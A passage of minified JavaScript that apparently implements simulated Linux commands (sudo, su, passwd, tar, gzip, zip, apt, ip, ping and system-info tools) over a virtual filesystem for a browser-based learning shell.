`),148):(e.sh.jobs=e.sh.jobs.filter(r=>r!==t),s.code)};L.wait=async e=>{for(let t of e.sh.jobs.filter(o=>o.state==="running"&&o!==e.io.job))for(;t.state==="running";)await e.wait(60)};L.nice=async e=>{let[t,o]=X({...e,args:e.args.map(n=>/^-\d+$/.test(n)?"-n"+n.slice(1):n)},"n:",{"adjustment:":"n"},{stopAtFirst:!0});if(!o.length){e.out(`0
`);return}return+(t.n??10)<0&&e.who.name!=="root"&&e.err(`nice: cannot set niceness: Permission denied
`),e.sh.invoke(o,e.io)};L.renice=e=>{let t=e.args.filter(s=>s!=="-n"&&s!=="-p"),o=+t[0],n=e.sh.procs.get(t[1]);if(!n)return e.err(`renice: failed to get priority for ${t[1]} (process ID): No such process
`),1;if(e.who.name!=="root"&&(n.user!==e.who.name||o<n.ni))return e.err(`renice: failed to set priority for ${n.pid} (process ID): ${n.user!==e.who.name?"Operation not permitted":"Permission denied"}
`),1;e.out(`${n.pid} (process ID) old priority ${n.ni}, new priority ${o}
`),n.ni=o};L.nohup=async e=>{if(!e.args.length)throw new Q(`nohup: missing operand
Try 'nohup --help' for more information.`,125);e.err(`nohup: ignoring input and appending output to 'nohup.out'
`);let t=e.abs("nohup.out");return e.sh.invoke(e.args,{...e.io,tty:!1,out:o=>e.vfs.write(t,o,e.who,{append:!0})})};L.time=async e=>{let t=performance.now(),o=e.args.length?await e.sh.invoke(e.args,e.io):0,n=(performance.now()-t)/1e3;return e.err(`
real	0m${n.toFixed(3)}s
user	0m${(n*.4).toFixed(3)}s
sys	0m${(n*.1).toFixed(3)}s
`),o};L.timeout=async e=>{let[,t]=X(e,"s:k:",{},{stopAtFirst:!0}),o=parseFloat(t[0])*1e3,n=e.sh.newJob(t.slice(1).join(" "));n.start(async()=>{try{return await e.sh.invoke(t.slice(1),{...e.io,job:n})}catch(a){if(a instanceof Le)return 124;throw a}});let s=setTimeout(()=>n.interrupt(),o),r=await n.done;return clearTimeout(s),r.code};L.watch=async e=>{let[t,o]=X(e,"n:d",{},{stopAtFirst:!0}),n=+(t.n??2);for(;;){let s="";await e.sh.invoke(o,{...e.io,tty:!1,out:r=>s+=r,err:r=>s+=r}),e.term.clear(),e.out(`Every ${n.toFixed(1)}s: ${o.join(" ")}${ie(e.sh.host+": "+me("%T",e.sh.now()),30)}

${s}`),await e.wait(n*1e3)}};var $s=(e,t=[])=>{let o=[];return e.forEach(n=>n.forEach((s,r)=>{o[r]=Math.max(o[r]??0,String(s).length)})),e.map(n=>n.map((s,r)=>t.includes(r)?ie(s,o[r]):r===n.length-1?s:ge(s,o[r])).join(" ")+`
`).join("")};L.free=e=>{let[t]=X(e,"hmgbs:"),o=t.h?n=>We(n*1024).replace(/([KMG])$/,"$1i"):t.m?n=>Math.round(n/1024):t.g?n=>Math.round(n/1048576):n=>n;e.out(`               total        used        free      shared  buff/cache   available
Mem:    ${[4001280,1183420,1914260,21044,1139316,2817860].map(n=>ie(o(n),12)).join("")}
Swap:   ${[2097148,0,2097148].map(n=>ie(o(n),12)).join("")}
`)};L.df=e=>{let[t,o]=X(e,"hTiam",{"human-readable":"h"}),n=[["tmpfs","tmpfs",400128,1132,"/run"],["/dev/vda1","ext4",40470732,31162464,"/"],["tmpfs","tmpfs",2000640,0,"/dev/shm"],["/dev/vda15","vfat",106832,6186,"/boot/efi"],["/dev/vdb1","ext4",102626232,18473720,"/srv"]];if(o.length&&(n=o.flatMap(r=>{let a=e.abs(r);return e.vfs.exists(a)?[n.filter(l=>a===l[4]||a.startsWith(l[4]==="/"?"/":l[4]+"/")).sort((l,d)=>d[4].length-l[4].length)[0]]:(e.err(`df: ${r}: No such file or directory
`),[])})),!n.length)return 1;let s=r=>t.h?We(r*1024):r;e.out($s([["Filesystem",...t.T?["Type"]:[],t.h?"Size":"1K-blocks","Used",t.h?"Avail":"Available","Use%","Mounted on"],...n.map(([r,a,l,d,c])=>[r,...t.T?[a]:[],s(l),s(d),s(l-d),Math.ceil(d/l*100)+"%",c])],t.T?[2,3,4,5]:[1,2,3,4]))};L.du=e=>{let[t,o]=X(e,"shakcd:mb",{summarize:"s","human-readable":"h",all:"a","max-depth:":"d",total:"c"}),n=a=>t.b?a:t.h?We(a):t.m?Math.ceil(a/1048576):Math.ceil(a/1024),s=0,r=0;for(let a of o.length?o:["."]){let l=e.abs(a);if(!e.vfs.exists(l)){e.err(`du: cannot access '${a}': No such file or directory
`),r=1;continue}let d=t.s?0:t.d!=null?+t.d:1/0,c=(h,p,u)=>{let m=e.vfs.get(h,{follow:!1}),f=m.t==="f"?t.b?e.vfs.size(m):Math.ceil(e.vfs.size(m)/4096)*4096:m.t==="l"?0:4096;if(m.t==="d")if(e.vfs.can(m,"r",e.who)&&e.vfs.can(m,"x",e.who))for(let[w]of e.vfs.list(h,e.who))f+=c(ce(w,h),p.replace(/\/$/,"")+"/"+w,u+1);else e.err(`du: cannot read directory '${p}': Permission denied
`),r=1;return u<=d&&(m.t==="d"||t.a||u===0)&&e.out(`${n(f)}	${p}
`),f};s+=c(l,a,0)}return t.c&&e.out(`${n(s)}	total
`),r};L.lsblk=e=>e.out(`NAME    MAJ:MIN RM  SIZE RO TYPE MOUNTPOINTS
vda     252:0    0   40G  0 disk 
├─vda1  252:1    0 39.9G  0 part /
├─vda14 252:14   0    4M  0 part 
└─vda15 252:15   0  106M  0 part /boot/efi
vdb     252:16   0  100G  0 disk 
└─vdb1  252:17   0  100G  0 part /srv
`);L.lscpu=e=>e.out(`Architecture:             x86_64
  CPU op-mode(s):         32-bit, 64-bit
  Address sizes:          46 bits physical, 48 bits virtual
  Byte Order:             Little Endian
CPU(s):                   4
  On-line CPU(s) list:    0-3
  Thread(s) per core:     2
  Core(s) per socket:     2
  Socket(s):              1
Caches (sum of all):      
  L1d:                    64 KiB (2 instances)
  L1i:                    64 KiB (2 instances)
  L2:                     2 MiB (2 instances)
  L3:                     32 MiB (1 instance)
`);L.who=e=>e.out(`${ge(e.sh.frames[0]?.user.name??e.who.name,8)} pts/0        ${me("%F",e.sh.now())} 09:14 (10.20.4.31)
ops      pts/1        ${me("%F",e.sh.now()-864e5)} 17:52 (10.20.4.8)
`);L.w=e=>{L.uptime(e),e.out(`USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
${ge(e.who.name,8)} pts/0    10.20.4.31       09:14    0.00s  0.04s  0.00s w
ops      pts/1    10.20.4.8        Tue17   15:22m 0.21s  0.18s -bash
`)};L.last=e=>e.out(["learner  pts/0        10.20.4.31       Wed Nov 18 09:14   still logged in","ops      pts/1        10.20.4.8        Tue Nov 17 17:52   still logged in","ops      pts/0        10.20.4.8        Mon Nov 16 08:40 - 18:03  (09:23)","reboot   system boot  6.8.0-49-generic Thu Oct  8 03:01   still running"].join(`
`)+`

wtmp begins Thu Oct  1 00:00:12 2026
`);async function Cs(e,t,o){if(t.name==="root"||e.sh.sudoUntil>Date.now())return!0;for(let n=0;n<3;n++){if(await e.term.ask(o,{secret:!0})===e.sh.users[t.name]?.password)return e.sh.sudoUntil=Date.now()+9e5,!0;n<2&&e.err(`Sorry, try again.
`)}return e.err(`sudo: 3 incorrect password attempts
`),!1}L.sudo=async e=>{let[t,o]=X(e,"iu:lsknvEHb",{login:"i","user:":"u"},{stopAtFirst:!0});if(t.k)return e.sh.sudoUntil=0,0;if(!o.length&&!t.i&&!t.s&&!t.l&&!t.v)throw new Q(`usage: sudo -h | -K | -k | -V
usage: sudo [-u user] command [arg ...]
usage: sudo -i | -s`);if(!e.sh.find("sudo"))return 127;if(!await Cs(e,e.who,`[sudo] password for ${e.who.name}: `))return 1;if(e.who.name!=="root"&&!e.who.groups.includes("sudo"))return e.err(`${e.who.name} is not in the sudoers file.
This incident has been reported to the administrator.
`),e.sh.note("egg","incident"),1;if(t.l)return e.out(`Matching Defaults entries for ${e.who.name} on ${e.sh.host}:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin

User ${e.who.name} may run the following commands on ${e.sh.host}:
    (ALL : ALL) ALL
`),0;let n=t.u??"root";if(!e.sh.users[n]||n==="_groups")return e.err(`sudo: unknown user ${n}
sudo: error initializing audit plugin sudoers_audit
`),1;if(t.i||t.s)return cn(e,n,t.i),0;if(["cd","export","alias","source"].includes(o[0]))return e.err(`sudo: ${o[0]}: command not found
${o[0]==="cd"?`sudo: "cd" is a shell built-in command, it cannot be run directly.
sudo: the -s option may be used to run a privileged shell.
sudo: the -D option may be used to run a command in a specific directory.
`:""}`),1;let s=e.sh.user,r={...e.sh.vars};e.sh.user={name:n,...e.sh.users[n]},Object.assign(e.sh.vars,{USER:n,LOGNAME:n,SUDO_USER:s.name,PATH:"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"}),e.sh.note("sudo",o[0]);let a=e.sh.frames.length;try{return e.sh.find(o[0])?await e.sh.invoke(o,e.io):(e.err(`sudo: ${o[0]}: command not found
`),1)}finally{e.sh.frames.length===a&&(e.sh.user=s,e.sh.vars={...r,OLDPWD:e.sh.vars.OLDPWD})}};function cn(e,t,o=!0){let n=e.sh.cwd;e.sh.pushFrame("su",()=>{e.sh.login(t),o||(e.sh.cwd=n)}),e.sh.note("became",t)}L.su=async e=>{let o=e.args.filter(n=>n!=="-"&&n!=="-l")[0]??"root";if(!e.sh.users[o]||o==="_groups")return e.err(`su: user ${o} does not exist or the user entry does not contain all the required fields
`),1;if(e.who.name!=="root"){let n=await e.term.ask("Password: ",{secret:!0});if(!e.sh.users[o].password||n!==e.sh.users[o].password)return await e.wait(700),e.err(`su: Authentication failure
`),1}cn(e,o,e.args.includes("-")||e.args.includes("-l"))};L.passwd=async e=>{let t=e.args[0]??e.who.name;if(!e.sh.users[t])return e.err(`passwd: user '${t}' does not exist
`),1;if(t!==e.who.name&&e.who.name!=="root")return e.err(`passwd: You may not view or modify password information for ${t}.
`),1;if(e.who.name!=="root"&&(e.out(`Changing password for ${t}.
`),await e.term.ask("Current password: ",{secret:!0})!==e.sh.users[t].password))return e.err(`passwd: Authentication token manipulation error
passwd: password unchanged
`),10;let o=await e.term.ask("New password: ",{secret:!0});if(o.length<8)return e.err(`BAD PASSWORD: The password is shorter than 8 characters
passwd: password unchanged
`),10;if(o!==await e.term.ask("Retype new password: ",{secret:!0}))return e.err(`Sorry, passwords do not match.
passwd: password unchanged
`),10;e.sh.users[t].password=o,e.sh.note("passwd-set"),e.out(`passwd: password updated successfully
`)};var yt=e=>{let t="";for(let o=0;o<e.length;o+=8192)t+=String.fromCharCode(...e.subarray(o,o+8192));return t},hn=e=>Uint8Array.from(e,t=>t.charCodeAt(0)&255),Hs=e=>!e.some(t=>t===0||t>127&&t<160),Jt=e=>Hs(e)?{data:new TextDecoder().decode(e),bin:!1}:{data:yt(e),bin:!0};async function pn(e,t){let o=new Blob([e]).stream().pipeThrough(t);return new Uint8Array(await new Response(o).arrayBuffer())}var mo=e=>pn(e,new CompressionStream("gzip")),fo=async e=>{try{return await pn(e,new DecompressionStream("gzip"))}catch{return null}};function As(e){let t=[],o=new TextEncoder;for(let a of e){let l=new Uint8Array(512),d=(p,u,m)=>l.set(o.encode(p).slice(0,m),u),c=(p,u,m)=>d(p.toString(8).padStart(m-1,"0"),u,m),h=a.node.t==="f"?Ye(a.node):new Uint8Array;d(a.name,0,100),c(a.node.mode&4095,100,8),c(1e3,108,8),c(1e3,116,8),c(h.length,124,12),c(Math.floor(a.node.m/1e3),136,12),d("        ",148,8),d(a.node.t==="d"?"5":a.node.t==="l"?"2":"0",156,1),a.node.t==="l"&&d(a.node.target,157,100),d("ustar\x0000",257,8),d(a.node.u,265,32),d(a.node.g,297,32),d(l.reduce((p,u)=>p+u,0).toString(8).padStart(6,"0")+"\0 ",148,8),t.push(l,h,new Uint8Array((512-h.length%512)%512))}t.push(new Uint8Array(1024));let n=t.reduce((a,l)=>a+l.length,0),s=new Uint8Array(n),r=0;for(let a of t)s.set(a,r),r+=a.length;return s}function Ms(e){let t=new TextDecoder,o=[],n=0,s=(r,a)=>t.decode(e.slice(n+r,n+r+a)).replace(/\0.*$/s,"");if(s(257,5)!=="ustar")return null;for(;n+512<=e.length&&e[n];){let r=parseInt(s(124,12),8)||0;o.push({name:s(0,100),mode:parseInt(s(100,8),8),m:parseInt(s(136,12),8)*1e3,type:s(156,1),target:s(157,100),u:s(265,32),g:s(297,32),data:e.slice(n+512,n+512+r),size:r}),n+=512+Math.ceil(r/512)*512}return o}var Zt=(e,t)=>{let o=e.abs(t);return e.vfs.read(o,e.who),e.vfs.get(o,{who:e.who})};L.tar=async e=>{let t=[...e.args];t[0]&&!t[0].startsWith("-")&&(t[0]="-"+t[0]);let[o,n]=X({...e,args:t},"cxtrzjJvf:C:pk",{create:"c",extract:"x",list:"t",gzip:"z",verbose:"v","file:":"f","directory:":"C","exclude:":"X"},{code:2});if(!o.c&&!o.x&&!o.t)throw new Q(`tar: You must specify one of the '-Acdtrux', '--delete' or '--test-label' options
Try 'tar --help' or 'tar --usage' for more information.`,2);if(!o.f)throw new Q(o.c?`tar: Refusing to write archive contents to terminal (missing -f option?)
tar: Error is not recoverable: exiting now`:`tar: Refusing to read archive contents from terminal (missing -f option?)
tar: Error is not recoverable: exiting now`,2);let s=o.C?e.abs(o.C):e.sh.cwd,r=0;if(o.c){if(!n.length)throw new Q(`tar: Cowardly refusing to create an empty archive
Try 'tar --help' or 'tar --usage' for more information.`,2);let c=[],h=!1;for(let u of n){let m=ce(u,s);if(!e.vfs.tryGet(m,{who:e.who})){e.err(`tar: ${u}: Cannot stat: No such file or directory
`),r=2;continue}u[0]==="/"&&!h&&(e.err("tar: Removing leading `/' from member names\n"),h=!0);for(let f of e.vfs.descend(m,e.who)){let w=(u.replace(/\/+$/,"")+f.path.slice(m.length)).replace(/^\/+/,"");if(f.path===e.abs(o.f)){e.err(`tar: ${w}: file is the archive; not dumped
`);continue}if(!(o.X&&de(f.path).match(new RegExp("^"+o.X.replace(/\./g,"\\.").replace(/\*/g,".*")+"$")))){if(f.node.t==="d"&&(w+="/"),f.node.t==="f"&&!e.vfs.can(f.node,"r",e.who)){e.err(`tar: ${w}: Cannot open: Permission denied
`),r=2;continue}c.push({name:w,node:f.node}),o.v&&e.out(w+`
`)}}}r&&e.err(`tar: Exiting with failure status due to previous errors
`);let p=As(c);return(o.z||/\.t?gz$/.test(o.f)&&o.z)&&(p=await mo(p)),e.vfs.write(e.abs(o.f),yt(p),e.who,{bin:!0}),e.sh.note("wrote",e.abs(o.f)),r||e.sh.note("tar-made"),r}let a;try{a=Ye(Zt(e,o.f))}catch(c){if(!(c instanceof ne))throw c;return e.err(`tar: ${o.f}: Cannot open: ${c.message}
tar: Error is not recoverable: exiting now
`),2}if(e.sh.note("read",e.abs(o.f)),a[0]===31&&a[1]===139)a=await fo(a);else if(o.z)return e.err(`
gzip: stdin: not in gzip format
tar: Child returned status 1
tar: Error is not recoverable: exiting now
`),2;let l=a&&Ms(a);if(!l)return e.err(`tar: This does not look like a tar archive
tar: Exiting with failure status due to previous errors
`),2;let d=n.length?l.filter(c=>n.some(h=>c.name===h||c.name.startsWith(h.replace(/\/?$/,"/")))):l;for(let c of n)l.some(h=>h.name.replace(/\/$/,"")===c.replace(/\/$/,""))||(e.err(`tar: ${c}: Not found in archive
`),r=2);for(let c of d){if(o.t){e.out(o.v?`${Ce({t:c.type==="5"?"d":c.type==="2"?"l":"f",mode:c.mode})} ${c.u}/${c.g} ${ie(c.size,9)} ${me("%F %H:%M",c.m)} ${c.name}
`:c.name+`
`);continue}o.v&&e.out(c.name+`
`);let h=ce(c.name,s);try{if(c.type==="5")e.vfs.mkdir(h,e.who,{parents:!0,mode:c.mode});else if(e.vfs.exists(xe(h))||e.vfs.mkdir(xe(h),e.who,{parents:!0}),c.type==="2")e.vfs.link(c.target,h,e.who);else{let p=Jt(c.data);e.vfs.write(h,p.data,e.who,{bin:p.bin,mode:c.mode,m:c.m})}}catch(p){if(!(p instanceof ne))throw p;e.err(`tar: ${c.name}: Cannot open: ${p.message}
`),r=2}}return r&&o.x&&e.err(`tar: Exiting with failure status due to previous errors
`),r};L.gzip=async e=>{let[t,o]=X(e,"dkcvflr123456789",{keep:"k",decompress:"d",stdout:"c",verbose:"v"}),n=t.d||e.name==="gunzip"||e.name==="zcat";if(!o.length){let r=e.stdin??"";if(n){let a=await fo(hn(r));if(!a)return e.err(`
gzip: stdin: not in gzip format
`),1;e.out(Jt(a).data)}else e.out(yt(await mo(new TextEncoder().encode(r))));return}let s=0;for(let r of o){let a;try{a=Zt(e,r)}catch(d){if(!(d instanceof ne))throw d;e.err(`gzip: ${r}: ${d.message}
`),s=1;continue}if(a.t==="d"){e.err(`gzip: ${r} is a directory -- ignored
`),s=2;continue}let l=Ye(a);if(n){let d=await fo(l);if(!d){e.err(`
gzip: ${r}: not in gzip format
`),s=1;continue}let c=Jt(d);if(t.c||e.name==="zcat"){e.out(c.data);continue}if(!/\.t?gz$/.test(r)){e.err(`gzip: ${r}: unknown suffix -- ignored
`),s=2;continue}e.vfs.write(e.abs(r.replace(/\.tgz$/,".tar").replace(/\.gz$/,"")),c.data,e.who,{bin:c.bin,mode:a.mode})}else{if(/\.gz$/.test(r)){e.err(`gzip: ${r} already has .gz suffix -- unchanged
`),s=2;continue}let d=await mo(l);if(t.c){e.out(yt(d));continue}e.vfs.write(e.abs(r+".gz"),yt(d),e.who,{bin:!0,mode:a.mode}),t.v&&e.err(`${r}:	${ie((100-d.length/Math.max(1,l.length)*100).toFixed(1),5)}% -- replaced with ${r}.gz
`)}t.k||e.vfs.remove(e.abs(r),e.who)}return s};L.gunzip=L.gzip;L.zcat=L.gzip;var Es=Array.from({length:256},(e,t)=>{for(let o=0;o<8;o++)t=t&1?3988292384^t>>>1:t>>>1;return t>>>0}),Ls=e=>{let t=-1;for(let o of e)t=Es[(t^o)&255]^t>>>8;return~t>>>0};L.zip=e=>{let[t,o]=X(e,"rq9e",{recurse:"r"});if(o.length<2)return e.err(`zip error: Nothing to do!
`),12;let n=o[0];/\.zip$/.test(n)||(n+=".zip");let s=[];for(let d of o.slice(1)){let c=e.abs(d);if(!e.vfs.exists(c)){e.out(`	zip warning: name not matched: ${d}
`);continue}for(let h of e.vfs.descend(c,e.who)){if(h.depth&&!t.r)break;let p=d.replace(/\/$/,"")+h.path.slice(c.length);h.node.t==="d"?s.push([p+"/",new Uint8Array]):h.node.t==="f"&&(e.vfs.read(h.path,e.who),s.push([p,Ye(h.node)]))}}if(!s.length)return e.out(`
zip error: Nothing to do! (${n})
`),12;let r="",a="",l=(d,c)=>{let h="";for(let p=0;p<c;p++)h+=String.fromCharCode(d>>>8*p&255);return h};for(let[d,c]of s){let h=l(20,2)+l(0,2)+l(0,2)+l(18944,2)+l(23410,2)+l(Ls(c),4)+l(c.length,4)+l(c.length,4)+l(d.length,2)+l(0,2),p=r.length;r+="PK"+h+d+yt(c),a+="PK"+l(20,2)+h+l(0,2)+l(0,2)+l(0,2)+l(0,4)+l(p,4)+d,t.q||e.out(`  adding: ${d} (stored 0%)
`)}e.vfs.write(e.abs(n),r+a+"PK"+l(0,4)+l(s.length,2)+l(s.length,2)+l(a.length,4)+l(r.length,4)+l(0,2),e.who,{bin:!0}),e.sh.note("wrote",e.abs(n))};L.unzip=e=>{let[t,o]=X(e,"lqod:"),n=o[0];if(!n)throw new Q("Usage: unzip [-l] [-d exdir] file[.zip]");if(!e.vfs.exists(e.abs(n))&&e.vfs.exists(e.abs(n+".zip"))&&(n+=".zip"),!e.vfs.exists(e.abs(n)))return e.err(`unzip:  cannot find or open ${n}, ${n}.zip or ${n}.ZIP.
`),9;let s=yt(Ye(Zt(e,n))),r=0,a=[],l=(c,h)=>{let p=0;for(let u=0;u<h;u++)p+=s.charCodeAt(r+c+u)*256**u;return p};for(;s.startsWith("PK",r);){let c=l(26,2),h=l(18,4),p=l(28,2);a.push([s.slice(r+30,r+30+c),s.slice(r+30+c+p,r+30+c+p+h)]),r+=30+c+p+h}if(!a.length)return e.err(`Archive:  ${n}
  End-of-central-directory signature not found.
`),9;if(e.out(`Archive:  ${n}
`),t.l)return e.out(`  Length      Date    Time    Name
---------  ---------- -----   ----
`+a.map(([c,h])=>`${ie(h.length,9)}  2026-11-18 09:16   ${c}
`).join("")+`---------                     -------
${ie(a.reduce((c,h)=>c+h[1].length,0),9)}                     ${a.length} file${a.length>1?"s":""}
`),0;let d=t.d?e.abs(t.d):e.sh.cwd;for(let[c,h]of a){let p=ce(c,d);if(c.endsWith("/"))e.vfs.mkdir(p,e.who,{parents:!0}),t.q||e.out(`   creating: ${c}
`);else{e.vfs.exists(xe(p))||e.vfs.mkdir(xe(p),e.who,{parents:!0});let u=Jt(hn(h));e.vfs.write(p,u.data,e.who,{bin:u.bin}),t.q||e.out(` extracting: ${c}
`)}}};var Re={tree:["2.1.1-2",48,"displays an indented directory tree, in color"],htop:["3.3.0-4",171,"interactive processes viewer"],jq:["1.7.1-3",65,"lightweight and flexible command-line JSON processor"],cowsay:["3.03+dfsg2-8",19,"configurable talking cow"],sl:["5.02-1",13,"correct you if you type `sl' by mistake"],ncdu:["1.19-0.1",48,"ncurses disk usage viewer"],tmux:["3.4-1",483,"terminal multiplexer"],nmap:["7.94",1694,"The Network Mapper"],fortune:["1.99.1-7.3",37,"provides fortune cookies on demand"],cmatrix:["2.0-6",17,'simulates the display from "The Matrix"'],zip:["3.0-13",176,"Archiver for .zip files"],unzip:["6.0-28",175,"De-archiver for .zip files"],curl:["8.5.0-2",227,"command line tool for transferring data with URL syntax"],vim:["9.1.0016-1",1881,"Vi IMproved - enhanced vi editor"],nano:["7.2-2",280,"small, friendly text editor inspired by Pico"]};L.apt=async e=>{let[t,o]=X(e,"yqs",{yes:"y",installed:"I",upgradable:"U"}),[n,...s]=o,r=e.who.name==="root",a=d=>!e.sh.missing.has(d)&&e.sh.cmds[d]&&e.vfs.exists("/usr/bin/"+d)||e.sh.installed?.has(d);if(!n)return e.out(`apt 2.7.14 (amd64)
Usage: apt [options] command

Most used commands:
  list - list packages based on package names
  search - search in package descriptions
  show - show package details
  install - install packages
  remove - remove packages
  update - update list of available packages
  upgrade - upgrade the system by installing/upgrading packages
`),0;if(["update","install","remove","upgrade","purge","autoremove"].includes(n)&&!r)return e.err(n==="update"?`Reading package lists... Done
E: Could not open lock file /var/lib/apt/lists/lock - open (13: Permission denied)
E: Unable to lock directory /var/lib/apt/lists/
`:`E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)
E: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?
`),100;let l=async d=>{e.tty&&await e.wait(d)};if(n==="update"){let d="http://archive.ubuntu.test/ubuntu noble";for(let[c,h]of["Hit:1 "+d+" InRelease","Get:2 "+d+"-updates InRelease [126 kB]","Get:3 "+d+"-security InRelease [126 kB]","Get:4 "+d+"-updates/main amd64 Packages [1,024 kB]"].entries())e.out(h+`
`),await l(c?260:120);return e.out(`Fetched 1,276 kB in 1s (1,204 kB/s)
Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
3 packages can be upgraded. Run 'apt list --upgradable' to see them.
`),e.sh.aptFresh=!0,e.sh.note("apt","update"),0}if(n==="install"||n==="remove"||n==="purge"){e.out(`Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
`);for(let p of s)if(!Re[p])return e.err(`E: Unable to locate package ${p}
`),100;if(!s.length)return 0;let d=n!=="install",c=s.filter(p=>d?a(p):!a(p));for(let p of s)c.includes(p)||e.out(d?`Package '${p}' is not installed, so not removed
`:`${p} is already the newest version (${Re[p][0]}).
`);if(!c.length)return e.out(`0 upgraded, 0 newly installed, 0 to remove and 3 not upgraded.
`),0;let h=c.reduce((p,u)=>p+Re[u][1],0);if(e.out(`The following ${d?"packages will be REMOVED":"NEW packages will be installed"}:
  ${c.join(" ")}
0 upgraded, ${d?0:c.length} newly installed, ${d?c.length:0} to remove and 3 not upgraded.
${d?"":`Need to get ${h} kB of archives.
`}After this operation, ${h*3} kB ${d?"disk space will be freed":"of additional disk space will be used"}.
`),!t.y&&!/^(y|yes|)$/i.test((await e.term.ask("Do you want to continue? [Y/n] ")).trim()))return e.out(`Abort.
`),1;for(let p of c){if(d){e.out(`Removing ${p} (${Re[p][0]}) ...
`),e.sh.missing.add(p),e.sh.installed?.delete(p),e.vfs.exists("/usr/bin/"+p)&&e.vfs.remove("/usr/bin/"+p,null);continue}e.out(`Get:1 http://archive.ubuntu.test/ubuntu noble/universe amd64 ${p} amd64 ${Re[p][0]} [${Re[p][1]} kB]
`),await l(380),e.out(`Selecting previously unselected package ${p}.
(Reading database ... 118432 files and directories currently installed.)
Preparing to unpack .../${p}_${Re[p][0]}_amd64.deb ...
Unpacking ${p} (${Re[p][0]}) ...
`),await l(320),e.out(`Setting up ${p} (${Re[p][0]}) ...
Processing triggers for man-db (2.12.0-4build2) ...
`),(e.sh.installed??=new Set).add(p),e.sh.missing.delete(p),e.vfs.put("/usr/bin/"+p,{data:it,bin:!0,mode:493}),e.sh.note("apt","install",p)}return 0}if(n==="search"){let d=Object.entries(Re).filter(([c,h])=>(c+h[2]).toLowerCase().includes((s[0]??"").toLowerCase()));return e.out(`Sorting... Done
Full Text Search... Done
`+d.map(([c,h])=>`${e.tty?le.grn+c+le.r:c}/noble ${h[0]} amd64${a(c)?" [installed]":""}
  ${h[2]}

`).join("")),e.sh.note("apt","search"),0}if(n==="show"){let d=Re[s[0]];return d?(e.out(`Package: ${s[0]}
Version: ${d[0]}
Priority: optional
Section: universe/utils
Installed-Size: ${d[1]*3} kB
Download-Size: ${d[1]} kB
Description: ${d[2]}

`),0):(e.err(`N: Unable to locate package ${s[0]}
E: No packages found
`),100)}return n==="list"?(e.out(`Listing... Done
`+(t.U?`curl/noble-updates 8.5.0-2.6 amd64 [upgradable from: 8.5.0-2.4]
openssl/noble-updates 3.0.13-1.5 amd64 [upgradable from: 3.0.13-1.4]
tzdata/noble-updates 2026c-0 all [upgradable from: 2026a-0]
`:Object.entries(Re).filter(([d])=>!t.I||a(d)).map(([d,c])=>`${d}/noble ${c[0]} amd64${a(d)?" [installed]":""}
`).join(""))),0):n==="upgrade"?(e.out(`Reading package lists... Done
Calculating upgrade... Done
The following packages will be upgraded:
  curl openssl tzdata
3 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.
`),0):(e.err(`E: Invalid operation ${n}
`),100)};L["apt-get"]=L.apt;L.dpkg=e=>{if(e.args[0]==="-l")e.out(`Desired=Unknown/Install/Remove/Purge/Hold
||/ Name       Version          Architecture Description
+++-==========-================-============-=================================
`+Object.entries(Re).filter(([t])=>e.vfs.exists("/usr/bin/"+t)).map(([t,o])=>`ii  ${ge(t,10)} ${ge(o[0],16)} amd64        ${o[2]}
`).join(""));else if(e.args[0]==="-S"){let t=de(e.args[1]??"");e.out(`${Re[t]?t:"coreutils"}: /usr/bin/${t}
`)}else return e.err(`dpkg: error: need an action option
`),2};var it="ELF"+"\0".repeat(9)+"\0>\0\0\0\0"+"\0".repeat(40)+"/lib64/ld-linux-x86-64.so.2\0libc.so.6\0GNU\0",Ue=(e,t)=>/^\d+\.\d+\.\d+\.\d+$/.test(t)?t:e.sh.net.dns?.[t]??(t==="localhost"||t===e.sh.host?"127.0.0.1":null);L.ip=e=>{let[t,o]=X(e,"brcs46",{brief:"b"}),n=e.sh.net.ip??"10.20.4.17",s=o[0]??"";if(/^a/.test(s))e.out(e.args.some(r=>/^-br/.test(r))?`lo               UNKNOWN        127.0.0.1/8 ::1/128 
eth0             UP             ${n}/24 fe80::5054:ff:fe3a:91c4/64 
`:`1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 52:54:00:3a:91:c4 brd ff:ff:ff:ff:ff:ff
    inet ${n}/24 brd ${n.replace(/\d+$/,"255")} scope global eth0
       valid_lft forever preferred_lft forever
`);else if(/^r/.test(s))e.out(`default via ${n.replace(/\d+$/,"1")} dev eth0 proto static 
${n.replace(/\d+$/,"0")}/24 dev eth0 proto kernel scope link src ${n} 
`);else if(/^l/.test(s))e.out(`1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 state UNKNOWN
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 state UP
`);else if(/^n/.test(s))e.out(`${n.replace(/\d+$/,"1")} dev eth0 lladdr 52:54:00:12:35:02 REACHABLE
`);else return e.err(`Usage: ip [ OPTIONS ] OBJECT { COMMAND | help }
where  OBJECT := { address | link | route | neigh }
`),255};L.ping=async e=>{let[t,o]=X(e,"c:i:W:q4");if(!o[0])throw new Q("ping: usage error: Destination address required",1);let n=Ue(e,o[0]);if(!n)return e.err(`ping: ${o[0]}: Name or service not known
`),2;let s=e.sh.net.up?.includes(n)||n.startsWith("127.")||Object.values(e.sh.net.dns??{}).includes(n);e.out(`PING ${o[0]} (${n}) 56(84) bytes of data.
`);let r=[],a=0,l=t.c?+t.c:1/0;try{for(;a<l;){if(a++,s){let d=n.startsWith("127")?.03:.3+Math.random()*.5;r.push(d),e.out(`64 bytes from ${o[0]===n?"":o[0]+" ("}${n}${o[0]===n?"":")"}: icmp_seq=${a} ttl=64 time=${d.toFixed(3)} ms
`)}a<l&&await e.wait(+(t.i??1)*1e3)}}catch(d){if(!(d instanceof Le))throw d}return e.out(`
--- ${o[0]} ping statistics ---
